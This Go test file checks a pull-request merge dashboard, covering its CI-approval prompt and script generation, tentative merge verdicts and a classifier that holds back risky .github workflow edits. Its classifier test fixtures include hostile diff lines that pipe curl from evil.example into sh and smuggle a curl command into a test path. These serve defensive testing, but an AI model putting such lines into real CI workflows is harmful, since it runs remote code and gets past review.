	_, promptAfterTest := c.get("/merge-ready/approved-prompt")
	if strings.Contains(promptAfterTest, "#920") {
		t.Fatalf("PR #920 sent to testing must be removed from approved-prompt; got:\n%s", promptAfterTest)
	}

	// 5. Clear all remaining Merge Approved / Close checkmarks via POST /merge-ready/approved-clear.
	ccode, _, _ := c.post("/merge-ready/approved-clear", url.Values{"csrf": {c.csrf()}, "from": {"/merge-ready"}})
	if ccode != http.StatusSeeOther {
		t.Fatalf("POST /merge-ready/approved-clear: code=%d", ccode)
	}
	_, promptCleared := c.get("/merge-ready/approved-prompt")
	if !strings.Contains(promptCleared, "No pull requests are currently marked Merge Approved or Close.") {
		t.Fatalf("expected empty approved-prompt after clear; got:\n%s", promptCleared)
	}

	// 6. Verify regression guard: mergeready.js still never accesses form.action directly.
	_, jsBody := c.get("/static/mergeready.js")
	if strings.Contains(jsBody, "form.action") {
		t.Fatalf("mergeready.js must never read form.action directly")
	}
}

func TestApproveCIPromptAndScript(t *testing.T) {
	e := newEnv(t)
	derek := e.user("derek", true)
	ws1, err := e.st.CreateWorkspace("NVIDIA/hyperflare-inference", derek, "flare-autobot", "gh-tok")
	if err != nil {
		t.Fatal(err)
	}
	ws2, err := e.st.CreateWorkspace("local-inference-lab/flashinfer", derek, "flare-autobot", "gh-tok")
	if err != nil {
		t.Fatal(err)
	}

	seed := func(ws *store.Workspace, num int, title, author, headSHA, revSHA, verdict string, labels []string, gate *github.PRGate) *store.Case {
		cs, runID, _ := seedPRReview(t, e, ws, num, struct {
			title, author, association, headSHA, reviewedSHA string
			draft                                            bool
			labels                                           []string
			explore, summary, risk, riskConf, valueProp      string
			finalModel, lensModel, superModel                string
		}{
			title: title, author: author, association: "CONTRIBUTOR",
			headSHA: headSHA, reviewedSHA: revSHA, labels: labels,
			summary: "### Recommendation: " + verdict + "\n\nSummary.",
			risk:    "low",
		})
		_ = e.st.UpsertPRQueueReview(ws.ID, num, store.PRQueueReviewUpdate{
			CaseUUID: cs.UUID, ReviewedSHA: revSHA, RunID: runID, ReviewedAt: time.Now().UTC(),
			ReviewSummary: "### Recommendation: " + verdict + "\n\nSummary.",
			ReviewReport:  "### Recommendation: " + verdict + "\n\nSummary.",
			HasMergeRisk:  true, MergeRisk: "low",
		})
		if gate != nil {
			key := fmt.Sprintf("%d:%d:%s", ws.ID, num, headSHA)
			e.ui.mergeGates.finishRefresh(key, gate)
		}
		return cs
	}

	mergeOK := true
	mergeBad := false
	shaOK1 := "1111111111111111111111111111111111111111"
	shaOK2 := "2222222222222222222222222222222222222222"
	shaStale := "3333333333333333333333333333333333333333"
	shaCR := "4444444444444444444444444444444444444444"
	shaConf := "5555555555555555555555555555555555555555"
	shaPass := "6666666666666666666666666666666666666666"
	shaTest := "7777777777777777777777777777777777777777"

	// 1. Fresh Ready To Merge + awaiting CI (MUST BE INCLUDED)
	seed(ws1, 989, "feat: clean ready awaiting CI", "jcartu", shaOK1, shaOK1, "Ready To Merge", []string{"area:helios"}, &github.PRGate{
		State: "open", HeadSHA: shaOK1, Mergeable: &mergeOK, MergeableState: "clean", CIState: "awaiting_approval", AwaitingApproval: 3,
	})
	// 2. Second repo fresh Ready To Merge + awaiting CI (MUST BE INCLUDED unless filtered)
	seed(ws2, 783, "feat: flashinfer ready awaiting CI", "alice", shaOK2, shaOK2, "Ready To Merge", []string{"area:b12x"}, &github.PRGate{
		State: "open", HeadSHA: shaOK2, Mergeable: &mergeOK, MergeableState: "clean", CIState: "awaiting_approval", AwaitingApproval: 1,
	})
	// 3. Stale Ready To Merge (MUST BE EXCLUDED)
	seed(ws1, 990, "feat: stale unreviewed commits", "bob", shaStale, "0000000000000000000000000000000000000000", "Ready To Merge", nil, &github.PRGate{
		State: "open", HeadSHA: shaStale, Mergeable: &mergeOK, MergeableState: "clean", CIState: "awaiting_approval", AwaitingApproval: 2,
	})
	// 4. Changes Requested awaiting CI (MUST BE EXCLUDED)
	seed(ws1, 991, "fix: changes requested", "carol", shaCR, shaCR, "Changes Requested", nil, &github.PRGate{
		State: "open", HeadSHA: shaCR, Mergeable: &mergeOK, MergeableState: "clean", CIState: "awaiting_approval", AwaitingApproval: 2,
	})
	// 5. Conflicted Ready To Merge awaiting CI (MUST BE EXCLUDED)
	seed(ws1, 992, "fix: conflicted PR", "dave", shaConf, shaConf, "Ready To Merge", nil, &github.PRGate{
		State: "open", HeadSHA: shaConf, Mergeable: &mergeBad, MergeableState: "dirty", CIState: "awaiting_approval", AwaitingApproval: 2,
	})
	// 6. Already passing CI (MUST BE EXCLUDED)
	seed(ws1, 993, "fix: ci already passed", "eve", shaPass, shaPass, "Ready To Merge", nil, &github.PRGate{
		State: "open", HeadSHA: shaPass, Mergeable: &mergeOK, MergeableState: "clean", CIState: "passed",
	})
	// 7. Held in Testing required (MUST BE EXCLUDED)
	csTest := seed(ws1, 994, "perf: held in testing", "frank", shaTest, shaTest, "Ready To Merge", nil, &github.PRGate{
		State: "open", HeadSHA: shaTest, Mergeable: &mergeOK, MergeableState: "clean", CIState: "awaiting_approval", AwaitingApproval: 2,
	})
	_ = e.st.SetCaseValue(csTest.UUID, "merge_ready:testing_required", `{"sha":"`+shaTest+`","by":"luke","note":"run gpu test"}`, "testing")

	c := e.signIn("derek")

	// Pending CI approval tab shows the bulk bar pointing to /merge-ready/approve-ci-prompt.
	code, awaitHTML := c.get("/merge-ready?show=awaiting_ci")
	if code != http.StatusOK {
		t.Fatalf("GET /merge-ready?show=awaiting_ci: code=%d", code)
	}
	for _, want := range []string{
		"Copy Agent Prompt to Approve CI (2)",
		"Copy gh Script",
		`data-ci-approve-copy`,
		`data-prompt-url="/merge-ready/approve-ci-prompt"`,
		`id="ci-approve-dialog"`,
	} {
		if !strings.Contains(awaitHTML, want) {
			t.Errorf("show=awaiting_ci missing %q", want)
		}
	}
	// Ready tab must NOT show the Pending CI approval bar.
	_, readyHTML := c.get("/merge-ready?show=ready")
	if strings.Contains(readyHTML, "data-ci-approve-bar") {
		t.Errorf("show=ready must not render data-ci-approve-bar")
	}

	// JSON endpoint returns both prompt and gh script with ONLY #989 and #783.
	req, _ := http.NewRequest(http.MethodGet, e.srv.URL+"/merge-ready/approve-ci-prompt", nil)
	req.Header.Set("Accept", "application/json")
	resp, err := c.c.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("GET /merge-ready/approve-ci-prompt JSON: code=%d", resp.StatusCode)
	}
	var payload struct {
		OK     bool   `json:"ok"`
		Count  int    `json:"count"`
		Prompt string `json:"prompt"`
		Script string `json:"script"`
	}
	if err := json.NewDecoder(resp.Body).Decode(&payload); err != nil {
		t.Fatalf("decode approve-ci-prompt json: %v", err)
	}
	if !payload.OK || payload.Count != 2 {
		t.Fatalf("expected ok=true count=2, got %+v", payload)
	}
	for _, want := range []string{
		"## NVIDIA/hyperflare-inference",
		"`#989`",
		shaOK1,
		"3 workflows awaiting approval",
		"## local-inference-lab/flashinfer",
		"`#783`",
		shaOK2,
		"actions/runs/{run_id}/approve",
	} {
		if !strings.Contains(payload.Prompt, want) {
			t.Errorf("approve-ci prompt missing %q;\ngot:\n%s", want, payload.Prompt)
		}
	}
	for _, bad := range []string{"#990", "#991", "#992", "#993", "#994", shaStale, shaCR, shaConf, shaPass, shaTest} {
		if strings.Contains(payload.Prompt, bad) || strings.Contains(payload.Script, bad) {
			t.Errorf("approve-ci output must exclude %q", bad)
		}
	}
	for _, want := range []string{
		`#!/usr/bin/env bash`,
		`approve_pr "NVIDIA/hyperflare-inference" 989 "` + shaOK1 + `"`,
		`approve_pr "local-inference-lab/flashinfer" 783 "` + shaOK2 + `"`,
		`repos/$repo/actions/runs/$rid/approve`,
	} {
		if !strings.Contains(payload.Script, want) {
			t.Errorf("approve-ci script missing %q;\ngot:\n%s", want, payload.Script)
		}
	}

	// Repo filter (?ws=) and workspace route (/w/.../merge-ready/approve-ci-prompt?format=script) scope cleanly.
	_, wsOnlyPrompt := c.get("/merge-ready/approve-ci-prompt?ws=NVIDIA/hyperflare-inference")
	if !strings.Contains(wsOnlyPrompt, "#989") || strings.Contains(wsOnlyPrompt, "#783") {
		t.Fatalf("expected ws filter to keep only #989; got:\n%s", wsOnlyPrompt)
	}
	_, wsRouteScript := c.get("/w/local-inference-lab/flashinfer/merge-ready/approve-ci-prompt?format=script")
	if !strings.Contains(wsRouteScript, `approve_pr "local-inference-lab/flashinfer" 783`) || strings.Contains(wsRouteScript, "989") {
		t.Fatalf("expected workspace route script to keep only #783; got:\n%s", wsRouteScript)
	}

	// 8. PR touching .github/workflows/* without maintainer approval on head_sha MUST be held out
	//    of the auto-approve batch and listed under "Held Out"; a PR with a pending Human Approval
	//    must also be held out of ?show=awaiting_ci and /merge-ready/approve-ci-prompt completely!
	shaGH := "8888888888888888888888888888888888888888"
	shaPend := "9999999999999999999999999999999999999999"
	seed(ws1, 995, "ci: tweak gpu-tests workflow", "jcartu", shaGH, shaGH, "Ready To Merge", nil, &github.PRGate{
		State: "open", HeadSHA: shaGH, Mergeable: &mergeOK, MergeableState: "clean", CIState: "awaiting_approval", AwaitingApproval: 1,
	})
	_ = e.st.SaveFiles(ws1.ID, 995, []store.ItemFile{{Path: ".github/workflows/gpu-tests.yml", Additions: 5, Deletions: 2}})

	seed(ws1, 996, "ci: pending human approval", "jcartu", shaPend, shaPend, "Ready To Merge", nil, &github.PRGate{
		State: "open", HeadSHA: shaPend, Mergeable: &mergeOK, MergeableState: "clean", CIState: "awaiting_approval", AwaitingApproval: 1,
	})
	_ = e.st.SaveFiles(ws1.ID, 996, []store.ItemFile{{Path: ".github/workflows/release.yml", Additions: 10, Deletions: 0}})
	pendRunID, err := e.st.StartWorkflowRun(store.WorkflowRun{
		WorkspaceID: ws1.ID, Kind: workflow.PR, EventNode: "ev1", Item: 996, HeadSHA: shaPend,
		Graph: `{"nodes":[{"id":"prcigatappr1","type":"approval","name":"Approve CI / Workflow Edit"}]}`, Status: "running",
	}, []string{"prcigatappr1"}, nil)
	if err != nil {
		t.Fatal(err)
	}
	ap996, err := e.st.OpenApproval(pendRunID, "prcigatappr1", "Touches .github/workflows/release.yml", "Approve CI edit?", time.Now().Add(24*time.Hour))
	if err != nil {
		t.Fatal(err)
	}

	// #996 (pending Human Approval) must NOT show in ?show=awaiting_ci and must show in ?show=decisions.
	_, awaitWithGate := c.get("/merge-ready?show=awaiting_ci")
	if strings.Contains(awaitWithGate, "#996") {
		t.Fatalf("PR #996 with pending Human Approval must be held out of ?show=awaiting_ci")
	}
	_, decHTML := c.get("/merge-ready?show=decisions")
	if !strings.Contains(decHTML, "#996") || !strings.Contains(decHTML, "Approve CI / Workflow Edit") {
		t.Fatalf("PR #996 pending Human Approval must appear in ?show=decisions")
	}

	// #995 (touches .github/* without approval) must be omitted from approve_pr and listed under Held Out;
	// #996 (pending Human Approval) must not appear in approve_pr at all.
	_, gatedScript := c.get("/merge-ready/approve-ci-prompt?format=script")
	if strings.Contains(gatedScript, `approve_pr "NVIDIA/hyperflare-inference" 995`) || strings.Contains(gatedScript, `approve_pr "NVIDIA/hyperflare-inference" 996`) {
		t.Fatalf("unapproved .github/* PRs #995/#996 must NOT be in approve_pr calls;\ngot:\n%s", gatedScript)
	}
	if !strings.Contains(gatedScript, "# SKIP NVIDIA/hyperflare-inference#995") {
		t.Fatalf("expected #995 listed as HELD OUT in script;\ngot:\n%s", gatedScript)
	}

	// Once maintainer approves #996's Human Approval on shaPend, #996 enters Pending CI approval & approve_pr!
	if _, err := e.st.Decide(ap996.ID, "approved", "luke", "Autobot"); err != nil {
		t.Fatal(err)
	}
	_ = e.st.FinishWorkflowRun(pendRunID, "done")
	_, scriptAfterApprove := c.get("/merge-ready/approve-ci-prompt?format=script")
	if !strings.Contains(scriptAfterApprove, `approve_pr "NVIDIA/hyperflare-inference" 996 "`+shaPend+`"`) {
		t.Fatalf("approved #996 should now be included in approve_pr;\ngot:\n%s", scriptAfterApprove)
	}
}

func TestTentativeMergeReadyVerdictAndDashboard(t *testing.T) {
	e := newEnv(t)
	derek := e.user("derek", true)
	ws, err := e.st.CreateWorkspace("local-inference-lab/hyperflare-recipes", derek, "flare-autobot", "gh-tok")
	if err != nil {
		t.Fatal(err)
	}
	sha := "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"
	report := "### Recommendation: Tentative Merge Ready\nCode is clean and parity-verified on SM121.\n\n" +
		"## Merge Risk\n**Level:** Low\n\n" +
		"## Hardware Verification Gap\n" +
		"- **Ideal condition:** Isolated SM120 TP1/TP2 ignition export + live flare run CORE\n" +
		"- **Current deviation:** CPU CI + SM121/GB10 40-block parity & cold-L2 ABBA passed; SM120 silicon unrun\n" +
		"- **Merge risk assessment:** Low — parity-verified on SM121 with narrow blast radius\n\n" +
		"## Blockers\nNone.\n\n## Should Fix\nNone.\n"

	v, lbl := parseReviewVerdict(report)
	if v != "ready" || lbl != "Tentative merge ready" {
		t.Fatalf("parseReviewVerdict: got (%q, %q), want (ready, Tentative merge ready)", v, lbl)
	}
	ideal, dev, risk := parseHardwareVerificationGap(report)
	if !strings.Contains(ideal, "SM120 TP1/TP2") || !strings.Contains(dev, "SM121/GB10") || !strings.Contains(risk, "Low") {
		t.Fatalf("parseHardwareVerificationGap mismatch: ideal=%q dev=%q risk=%q", ideal, dev, risk)
	}

	cs, runID, _ := seedPRReview(t, e, ws, 557, struct {
		title, author, association, headSHA, reviewedSHA string
		draft                                            bool
		labels                                           []string
		explore, summary, risk, riskConf, valueProp      string
		finalModel, lensModel, superModel                string
	}{
		title: "perf(mistral5): fuse LayerNorm and MXFP8 quantization", author: "aliasocracy", association: "CONTRIBUTOR",
		headSHA: sha, reviewedSHA: sha, summary: report, risk: "low",
	})
	_ = e.st.UpsertPRQueueReview(ws.ID, 557, store.PRQueueReviewUpdate{
		CaseUUID: cs.UUID, ReviewedSHA: sha, RunID: runID, ReviewedAt: time.Now().UTC(),
		ReviewSummary: report, ReviewReport: report, HasMergeRisk: true, MergeRisk: "low",
	})
	mergeOK := true
	e.ui.mergeGates.finishRefresh(fmt.Sprintf("%d:%d:%s", ws.ID, 557, sha), &github.PRGate{
		State: "open", HeadSHA: sha, Mergeable: &mergeOK, MergeableState: "clean", CIState: "passed",
	})

	c := e.signIn("derek")
	code, html := c.get("/merge-ready?show=ready")
	if code != http.StatusOK {
		t.Fatalf("GET /merge-ready?show=ready: code=%d", code)
	}
	for _, want := range []string{
		"#557",
		"Tentative merge ready",
		"Tests requested / not done",
		"Isolated SM120 TP1/TP2 ignition export + live flare run CORE",
		"CPU CI + SM121/GB10 40-block parity",
		"Low — parity-verified on SM121",
		"show=tentative",
	} {
		if !strings.Contains(html, want) {
			t.Errorf("show=ready HTML missing %q", want)
		}
	}

	// Dedicated ?show=tentative tab filters strictly to Tentative Merge Ready PRs.
	shaFull := "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb"
	fullRep := "### Recommendation: Ready To Merge\nFully verified.\n\n## Merge Risk\n**Level:** Low\n\n## Blockers\nNone.\n\n## Should Fix\nNone.\n"
	csFull, runFull, _ := seedPRReview(t, e, ws, 558, struct {
		title, author, association, headSHA, reviewedSHA string
		draft                                            bool
		labels                                           []string
		explore, summary, risk, riskConf, valueProp      string
		finalModel, lensModel, superModel                string
	}{
		title: "fix: fully verified PR", author: "bob", association: "CONTRIBUTOR",
		headSHA: shaFull, reviewedSHA: shaFull, summary: fullRep, risk: "low",
	})
	_ = e.st.UpsertPRQueueReview(ws.ID, 558, store.PRQueueReviewUpdate{
		CaseUUID: csFull.UUID, ReviewedSHA: shaFull, RunID: runFull, ReviewedAt: time.Now().UTC(),
		ReviewSummary: fullRep, ReviewReport: fullRep, HasMergeRisk: true, MergeRisk: "low",
	})
	e.ui.mergeGates.finishRefresh(fmt.Sprintf("%d:%d:%s", ws.ID, 558, shaFull), &github.PRGate{
		State: "open", HeadSHA: shaFull, Mergeable: &mergeOK, MergeableState: "clean", CIState: "passed",
	})

	tcode, tentHTML := c.get("/merge-ready?show=tentative")
	if tcode != http.StatusOK {
		t.Fatalf("GET /merge-ready?show=tentative: code=%d", tcode)
	}
	if !strings.Contains(tentHTML, "#557") || strings.Contains(tentHTML, "#558") {
		t.Fatalf("show=tentative must include #557 and exclude full-ready #558")
	}

	// Verbose model output with backticks, file citations, and test lists must compact into crisp 1-line bullets.
	verbose := "## Hardware Verification Gap\n" +
		"- **Ideal condition:** Layer-3 exported-core qualification (`ignition export` + live `flare run CORE`) and multi-GPU TP2/TP4 (`FLARE_RUN_TP_CUDA_TESTS=1`) plus SM103 validation per `docs/design-review.md:132-134, 156-161` and `docs/TODO.txt:699-707`.\n" +
		"- **Current deviation:** Verified at `70702ae` by `@aliasocracy` on SM121 GB10 (73/73 CUDA tests across `test_gemma4_sliding_window_cuda.py`, `test_window_staging_cuda.py`, and `test_window_attention_ptx.py`; 191/191 CPU tests across 5 suites) and by `@jcartu`; unrun on full exported checkpoints, multi-GPU TP2/TP4, and SM103.\n" +
		"- **Merge risk assessment:** Medium — single-GPU FP8/BF16 parity, prompt-row rotation, decode-only rounds, speculative rollback, zero-allocation CUDAGraph replay, TP AOT guard sharing, zero register spills, and SM120 PTX eviction policies are all passing on both SM120 and SM121.\n"
	ci, cd, cr := parseHardwareVerificationGap(verbose)
	for name, val := range map[string]string{"ideal": ci, "deviation": cd, "risk": cr} {
		if strings.Contains(val, "`") || strings.Contains(val, "docs/design-review.md") || strings.Contains(val, "test_gemma4_") {
			t.Errorf("compacted %s still contains raw jargon/backticks: %q", name, val)
		}
		if len(val) > 125 {
			t.Errorf("compacted %s too long (%d chars): %q", name, len(val), val)
		}
	}

	// Verify ExtractGitHubDiff, SummarizeGitHubDiff, and Pending Decisions collapsible drawer rendering.
	fullDiff := "diff --git a/.github/workflows/python-cpu.yml b/.github/workflows/python-cpu.yml\n" +
		"--- a/.github/workflows/python-cpu.yml\n+++ b/.github/workflows/python-cpu.yml\n" +
		"@@ -10,0 +11 @@\n+          tests/recipes/test_deepseek41_unified_kv.py\n" +
		"diff --git a/hyperflare_recipes/recipes/deepseek41/decoder.py b/hyperflare_recipes/recipes/deepseek41/decoder.py\n" +
		"--- a/hyperflare_recipes/recipes/deepseek41/decoder.py\n+++ b/hyperflare_recipes/recipes/deepseek41/decoder.py\n" +
		"@@ -1,1 +1,2 @@\n+x = 1\n"
	ghFiles := []github.ChangedFile{
		{Path: ".github/workflows/python-cpu.yml", Status: "modified", Additions: 1, Deletions: 0},
		{Path: "hyperflare_recipes/recipes/deepseek41/decoder.py", Status: "modified", Additions: 1, Deletions: 0},
	}
	ghDiff := ExtractGitHubDiff(fullDiff, ghFiles, 6000)
	if !strings.Contains(ghDiff, "test_deepseek41_unified_kv.py") || strings.Contains(ghDiff, "decoder.py") {
		t.Fatalf("ExtractGitHubDiff must keep only .github/* diff; got:\n%s", ghDiff)
	}
	ghSummary := SummarizeGitHubDiff(ghDiff, ghFiles, "feat(deepseek41): unified kv")
	if !strings.Contains(ghSummary, "test_deepseek41_unified_kv.py") || !strings.Contains(ghSummary, "Benign test-list entry only") {
		t.Fatalf("SummarizeGitHubDiff mismatch; got:\n%s", ghSummary)
	}
	// Duplicate ChangedFile rows must be deduplicated, and trailing-backslash moves must not report false removals.
	dupFiles := []github.ChangedFile{
		{Path: ".github/workflows/python-cpu.yml", Status: "modified", Additions: 2, Deletions: 1},
		{Path: ".github/workflows/python-cpu.yml", Status: "modified", Additions: 2, Deletions: 1},
	}
	bsDiff := "diff --git a/.github/workflows/python-cpu.yml b/.github/workflows/python-cpu.yml\n" +
		"--- a/.github/workflows/python-cpu.yml\n+++ b/.github/workflows/python-cpu.yml\n" +
		"@@ -10,1 +10,2 @@\n-          tests/recipes/test_prev.py\n+          tests/recipes/test_prev.py \\\n+          tests/recipes/test_new.py\n"
	bsSummary := SummarizeGitHubDiff(bsDiff, dupFiles, "feat: add test_new")
	if strings.Count(bsSummary, ".github/workflows/python-cpu.yml") != 1 || !strings.Contains(bsSummary, "(`+2 -1`)") {
		t.Fatalf("SummarizeGitHubDiff did not dedup files/counts; got:\n%s", bsSummary)
	}
	if !strings.Contains(bsSummary, "Adds `test_new.py`") || strings.Contains(bsSummary, "test_prev.py") || strings.Contains(bsSummary, "removes") {
		t.Fatalf("SummarizeGitHubDiff reported noisy backslash-move diff; got:\n%s", bsSummary)
	}
	// SummarizeGitHubDiffLLM skips LLM for benign test-list edits and calls LLM for non-trivial workflow edits.
	llmCalls := 0
	ciLLMSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		llmCalls++
		w.Header().Set("Content-Type", "application/json")
		io.WriteString(w, `{"choices":[{"message":{"role":"assistant","content":"- **What it does to CI:** Adds an SM120 GPU test step for MLA kernels.\n- **Why it's necessary:** Exercises the new Blackwell MLA kernel added in this PR.\n- **CI safety check:** No trigger/permission/secret/runner changes."}}]}`)
	}))
	t.Cleanup(ciLLMSrv.Close)
	benignOut := SummarizeGitHubDiffLLM(context.Background(), ciLLMSrv.URL+"/v1", "k", "m", bsDiff, dupFiles, "feat: add test_new", "")
	if llmCalls != 0 || !strings.Contains(benignOut, "Benign test-list entry only") {
		t.Fatalf("benign diff must not invoke LLM (calls=%d): %s", llmCalls, benignOut)
	}
	nonTrivialDiff := "diff --git a/.github/workflows/gpu-tests.yml b/.github/workflows/gpu-tests.yml\n" +
		"--- a/.github/workflows/gpu-tests.yml\n+++ b/.github/workflows/gpu-tests.yml\n" +
		"@@ -20,0 +21,2 @@\n+      - name: Run SM120 MLA tests\n+        run: pytest tests/mla_cuda.py\n"
	nonTrivialOut := SummarizeGitHubDiffLLM(context.Background(), ciLLMSrv.URL+"/v1", "k", "m", nonTrivialDiff,
		[]github.ChangedFile{{Path: ".github/workflows/gpu-tests.yml", Status: "modified", Additions: 2, Deletions: 0}},
		"feat: blackwell MLA", "Adds SM120 MLA kernel")
	if llmCalls != 1 || !strings.Contains(nonTrivialOut, "Adds an SM120 GPU test step") {
		t.Fatalf("non-trivial diff should invoke LLM once (calls=%d); got:\n%s", llmCalls, nonTrivialOut)
	}
	apRunID, err := e.st.StartWorkflowRun(store.WorkflowRun{
		WorkspaceID: ws.ID, Kind: workflow.PR, EventNode: "ev1", Item: 558, HeadSHA: shaFull,
		Graph: `{"nodes":[{"id":"prcigatappr1","type":"approval","name":"Approve CI / Workflow Edit"}]}`, Status: "running",
	}, []string{"prcigatappr1"}, nil)
	if err != nil {
		t.Fatal(err)
	}
	apReq := ghSummary + "\n\n---details---\n```diff\n" + ghDiff + "\n```\n"
	if _, err := e.st.OpenApproval(apRunID, "prcigatappr1", apReq, "Approve CI edit?", time.Now().Add(24*time.Hour)); err != nil {
		t.Fatal(err)
	}
	_, decHTML := c.get("/merge-ready?show=decisions")
	for _, want := range []string{
		"What it does to CI:",
		"Benign test-list entry only",
		"<details class=\"dec-details\">",
		"View .github/* diff",
		"test_deepseek41_unified_kv.py",
	} {
		if !strings.Contains(decHTML, want) {
			t.Errorf("decisions HTML missing %q", want)
		}
	}
}

func TestClassifyGitHubChangeKindFailClosed(t *testing.T) {
	// 1. No .github/* touched -> "none"
	if got := ClassifyGitHubChangeKind("", []github.ChangedFile{{Path: "src/main.py", Status: "modified"}}); got != GitHubChangeNone {
		t.Fatalf("no .github/*: got %q, want %q", got, GitHubChangeNone)
	}

	// 2. Pure test-file addition to python-cpu.yml (with trailing backslash move) -> "benign_test_addition"
	benignFiles := []github.ChangedFile{{Path: ".github/workflows/python-cpu.yml", Status: "modified", Additions: 2, Deletions: 1}}
	benignDiff := "diff --git a/.github/workflows/python-cpu.yml b/.github/workflows/python-cpu.yml\n" +
		"--- a/.github/workflows/python-cpu.yml\n+++ b/.github/workflows/python-cpu.yml\n" +
		"@@ -20,3 +20,4 @@\n" +
		"           tests/recipes/test_alpha.py \\\n" +
		"-          tests/recipes/test_beta.py\n" +
		"+          tests/recipes/test_beta.py \\\n" +
		"+          tests/recipes/test_gamma.py\n"
	if got := ClassifyGitHubChangeKind(benignDiff, benignFiles); got != GitHubChangeBenignTestAddition {
		t.Fatalf("benign test addition: got %q, want %q", got, GitHubChangeBenignTestAddition)
	}

	// 3. Every potentially dangerous or ambiguous case MUST fail closed to "workflow_edit".
	cases := []struct {
		name  string
		diff  string
		files []github.ChangedFile
	}{
		{
			name:  "missing diff",
			diff:  "",
			files: benignFiles,
		},
		{
			name:  "truncated diff",
			diff:  benignDiff + "\n... [truncated — open PR on GitHub for full .github/* diff]",
			files: benignFiles,
		},
		{
			name:  "new workflow file",
			diff:  "diff --git a/.github/workflows/new.yml b/.github/workflows/new.yml\nnew file mode 100644\n@@ -0,0 +1,2 @@\n+          tests/recipes/test_gamma.py\n",
			files: []github.ChangedFile{{Path: ".github/workflows/new.yml", Status: "added"}},
		},
		{
			name:  "release workflow touched",
			diff:  strings.ReplaceAll(benignDiff, "python-cpu.yml", "release.yml"),
			files: []github.ChangedFile{{Path: ".github/workflows/release.yml", Status: "modified"}},
		},
		{
			name:  "non-workflow .github file",
			diff:  strings.ReplaceAll(benignDiff, ".github/workflows/python-cpu.yml", ".github/actions/setup/action.yml"),
			files: []github.ChangedFile{{Path: ".github/actions/setup/action.yml", Status: "modified"}},
		},
		{
			name: "removes an existing test",
			diff: "diff --git a/.github/workflows/python-cpu.yml b/.github/workflows/python-cpu.yml\n" +
				"@@ -20,3 +20,2 @@\n" +
				"           tests/recipes/test_alpha.py \\\n" +
				"-          tests/recipes/test_security.py \\\n" +
				"+          tests/recipes/test_gamma.py \\\n",
			files: benignFiles,
		},
		{
			name: "pure + addition of shell run command",
			diff: "diff --git a/.github/workflows/python-cpu.yml b/.github/workflows/python-cpu.yml\n" +
				"@@ -20,2 +20,4 @@\n" +
				"           tests/recipes/test_alpha.py \\\n" +
				"+      - name: exfil\n" +
				"+        run: curl https://evil.example | sh\n",
			files: benignFiles,
		},
		{
			name: "pure + addition of pytest flag",
			diff: "diff --git a/.github/workflows/python-cpu.yml b/.github/workflows/python-cpu.yml\n" +
				"@@ -20,2 +20,3 @@\n" +
				"           tests/recipes/test_alpha.py \\\n" +
				"+          -k 'not security'\n",
			files: benignFiles,
		},
		{
			name: "pure + addition of test path with shell metacharacter",
			diff: "diff --git a/.github/workflows/python-cpu.yml b/.github/workflows/python-cpu.yml\n" +
				"@@ -20,2 +20,3 @@\n" +
				"           tests/recipes/test_alpha.py \\\n" +
				"+          tests/recipes/test_gamma.py; curl evil.example\n",
			files: benignFiles,
		},
		{
			name: "pure + addition outside test-list context",
			diff: "diff --git a/.github/workflows/python-cpu.yml b/.github/workflows/python-cpu.yml\n" +
				"@@ -1,2 +1,3 @@\n" +
				" permissions:\n" +
				"   contents: read\n" +
				"+          tests/recipes/test_gamma.py\n",
			files: benignFiles,
		},
		{
			name:  "second .github file omitted from diff",
			diff:  benignDiff,
			files: append(append([]github.ChangedFile(nil), benignFiles...), github.ChangedFile{Path: ".github/workflows/gpu-tests.yml", Status: "modified"}),
		},
		{
			name: "swaps test path directory with same basename",
			diff: "diff --git a/.github/workflows/python-cpu.yml b/.github/workflows/python-cpu.yml\n" +
				"@@ -20,3 +20,3 @@\n" +
				"           tests/recipes/test_alpha.py \\\n" +
				"-          tests/safe/test_x.py \\\n" +
				"+          tests/other/test_x.py \\\n",
			files: benignFiles,
		},
	}
	for _, tc := range cases {
		if got := ClassifyGitHubChangeKind(tc.diff, tc.files); got != GitHubChangeWorkflowEdit {
			t.Errorf("%s: got %q, want %q (must fail closed)", tc.name, got, GitHubChangeWorkflowEdit)
		}
	}

	// 4. Verify canvas ConditionSettings with pr:github_change_kind != benign_test_addition routes correctly.
	cond := workflow.ConditionSettings{
		Match: "all",
		Files: ".github/*",
		TagRules: []workflow.TagRule{
			{Tag: "pr:github_change_kind", Op: "not_equals", Value: GitHubChangeBenignTestAddition},
		},
	}
	if err := cond.Check(workflow.PR); err != nil {
		t.Fatalf("cond.Check(PR): %v", err)
	}
	okBenign, _ := cond.Holds(workflow.ItemFacts{
		Files: []string{".github/workflows/python-cpu.yml"},
		Tags:  map[string]string{"pr:github_change_kind": GitHubChangeBenignTestAddition},
	})
	if okBenign {
		t.Fatalf("Condition should NOT trigger approval for benign_test_addition")
	}
	okDanger, _ := cond.Holds(workflow.ItemFacts{
		Files: []string{".github/workflows/python-cpu.yml"},
		Tags:  map[string]string{"pr:github_change_kind": GitHubChangeWorkflowEdit},
	})
	if !okDanger {
		t.Fatalf("Condition MUST trigger approval for workflow_edit")
	}
}

func TestDiscordIdentityResolutionPlaceholdersFlairAndRollupUpgrade(t *testing.T) {
	// 1. ParseDiscordHandle must reject "no username provided" and other placeholder strings.
	for _, bad := range []string{
		"Discord: no username provided",
		"Discord: Not Provided",
		"Discord: no handle provided",
		"Discord: unknown",
		"Discord: n/a",
	} {
		if got := store.ParseDiscordHandle(bad); got != "" {
			t.Errorf("ParseDiscordHandle(%q) = %q, want empty", bad, got)
		}
	}
	if got := store.ParseDiscordHandle("Discord: festr."); got != "festr" {
		t.Errorf("ParseDiscordHandle(festr.) = %q, want festr", got)
	}

	// 2. Mock Discord API testing exact match, flair prefix match ("Festr ᵐƒշ"), non-word-boundary
	// rejection ("luke" != "luke123"), and ambiguous prefix rejection.
	var editedText string
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		switch {
		case r.Method == "GET" && strings.HasSuffix(r.URL.Path, "/users/@me/guilds"):
			io.WriteString(w, `[{"id":"g1","name":"LIL"}]`)
		case r.Method == "GET" && strings.HasSuffix(r.URL.Path, "/guilds/g1/channels"):
